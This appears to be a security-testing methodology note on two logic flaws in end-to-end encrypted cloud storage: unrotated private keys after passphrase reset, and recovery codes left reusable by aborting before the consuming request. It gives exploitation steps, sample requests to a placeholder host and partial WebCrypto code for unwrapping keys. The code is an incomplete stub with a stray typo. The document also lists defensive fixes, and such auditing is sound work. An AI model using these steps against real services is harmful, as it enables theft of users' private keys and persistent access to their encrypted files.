# E2EE Cloud Storage: Recovery Code Consumption Bypass and Persistent Key Access

## Overview

E2EE cloud storage services use layered key management: user passphrase derives KEK via PBKDF2 that wraps private keys; recovery codes provide alternative KEK path through "recovery passphrase." Two common logic flaws: (1) passphrase reset only re-wraps existing private keys rather than rotating them → persistent access for anyone who ever extracted private keys; (2) multi-step recovery flows return all cryptographic material needed to decrypt private keys before recovery code is marked consumed → code reusable indefinitely.

## Indicators of Vulnerability

- `GET /safe` returns same public key values before and after passphrase reset — private keys not rotated
- Multi-step recovery flow: server returns wrapped key material in early step, only marks code consumed in later `PATCH`/`PUT` step
- Client-side JS uses `window.crypto.subtle.unwrapKey` or PBKDF2 — all decryption material visible in API responses
- Recovery code hash (`SHA256(recovery_code)`) used as URL parameter — no session-binding or nonce challenge before returning wrapped keys
- KDF params (salt, iteration count) returned inline alongside wrapped key material

## Exploitation Methodology

### Vulnerability 1: Persistent Key Access After Passphrase Reset

1. Extract user's private keys while access available (stolen session, XSS, etc.).
2. Wait for or induce victim to reset passphrase.
3. Call `GET /safe` post-reset, compare returned public key material with pre-reset values.
4. If public keys identical, underlying private keys unchanged — previously extracted keys remain valid permanently.

### Vulnerability 2: Recovery Code Consumption Bypass

1. Obtain valid recovery code.
2. Compute code hash: `SHA256(recovery_code)` — used as URL path segment.
3. Submit early-step recovery request to receive wrapped key material.
4. Perform all decryption client-side using WebCrypto API.
5. **Abort flow** — do not send final `PATCH /safe` request that would consume code.
6. Recovery code remains valid + can be reused.

```
Key hierarchy (E2EE pattern):
  recovery_code
    → PBKDF2(recovery_code, salt, iterations) → recovery_KEK
      → unwrap(recovery_passphrase) → recovery_passphrase
        → PBKDF2(recovery_passphrase, salt2, iterations2) → passphrase_KEK
          → unwrap(private_keys) → plaintext private signing + encryption keys
```

## Example Requests and Responses

```http
# Step 1: Fetch public key material — establish baseline before/after comparison
GET /safe HTTP/1.1
Host: api.target.example.com
Authorization: Bearer <session_token>

# Response:
# {
#   "public_key": {"n": "abc123...", "e": "AQAB"},
#   "wrapped_private_key": "base64encodedWrappedKey==",
#   "kdf_params": {"salt": "abc...", "iterations": 100000}
# }
# Record the public key "n" value — compare after passphrase reset.
# If "n" is identical → private keys were not rotated.
```

```http
# Step 2 (Vuln 2): Initiate recovery — server returns all decryption material
POST /safe/recovery-package/a3f1e2b4c5d6... HTTP/1.1
# ^^^ URL segment = SHA256(recovery_code) — no session binding required
Host: api.target.example.com
Content-Type: application/json

{}

# Response (server returns wrapped keys BEFORE consuming recovery code):
# {
#   "passphrase_protected_keys": "base64WrappedPrivateKeys==",
#   "recovery_code": {
#     "passphrase": {
#       "d": "base64WrappedRecoveryPassphrase=="
#     },
#     "keyDerivationInfo": {
#       "salt": "base64Salt==",
#       "iterations": 100000,
#       "hash": "SHA-256"
#     }
#   }
# }
# All material needed for client-side decryption is now in hand.
# Do NOT send the PATCH /safe request — recovery code stays valid.
```

```javascript
// Client-side decryption using WebCrypto API

async function extractPrivateKeys(recoveryCode, serverResponse) {
  // Step A: Derive KEK from recovery code using PBKDF2
  const keyMaterial = await window.crypto.subtle.importKey(
    "raw",
    new TextEncoder().encode(recoveryCode),
    { name: "PBKDF2" },
    false,
    ["deriveKey"]
  );
  const recoveryKEK = await window.crypto.subtle.deriveKey(
    {
      name: "PBKDF2",
      salt: base64ToArrayBuffer(serverResponse.recovery_code.keyDerivationInfo.salt),
      iterations: serverResponse.recovery_code.keyDerivationInfo.iterations,
      hash: "SHA-256"
    },
    keyMaterial,
    { name: "AES-KW", length: 256 },
    false,
    ["unwrapKey"]
  );

  // Step B: Unwrap recovery passphrase using recovery KEK
  const recoveryPassphrase = await window.crypto.subtle.unwrapKey(
    "raw",
    base64ToArrayBuffer(serverResponse.recovery_code.passphrase.d),
    recoveryKEK,
    { name: "AES-KW" },
    { name: "PBKDF2" },
    true,
    ["deriveKey"]
  );

  // Step C+D: Derive passphrase KEK → unwrap private keys (same pattern)
  return "private keys extracted — abort recovery flow without calling PATCH /safe";
}s
```

```http
# PATCH /safe is the step that consumes recovery code — do NOT send this:
# PATCH /safe HTTP/1.1
# { "new_wrapped_keys": "...", "recovery_code_consumed": true }
```

## Validation and Impact Demonstration

**CONFIRM (Vuln 1):** Record `n` value of RSA public key from `GET /safe`. Perform passphrase reset. Call `GET /safe` again. If `n` unchanged, private keys not rotated.

**CONFIRM (Vuln 2):** Call recovery-package endpoint w/ known recovery code hash. Perform all decryption steps in browser console via WebCrypto API. Verify plaintext private keys recovered. Call endpoint again — demonstrates no consumption occurred.

**POC:** Present two sequential calls to `POST /safe/recovery-package/<hash>` with same code hash, both returning 200 w/ fresh key material.

## Key Takeaways

- Passphrase reset must rotate underlying key pair — re-wrapping same private key w/ new KEK doesn't revoke access for anyone who previously extracted private key.
- Multi-step recovery flows must consume recovery credential at earliest step where cryptographic material is returned — not at final confirmation step.
- WebCrypto API makes client-side key operations fully inspectable in browser DevTools; all parameters visible in API responses can replicate decryption off-site.
- Recovery code hashes as URL path segments provide no session binding — server cannot distinguish legitimate recovery from replay.
- Auditing E2EE: map full key hierarchy, identify every API call returning wrapped key material, check whether wrapping key's validity is revoked before or after that disclosure.
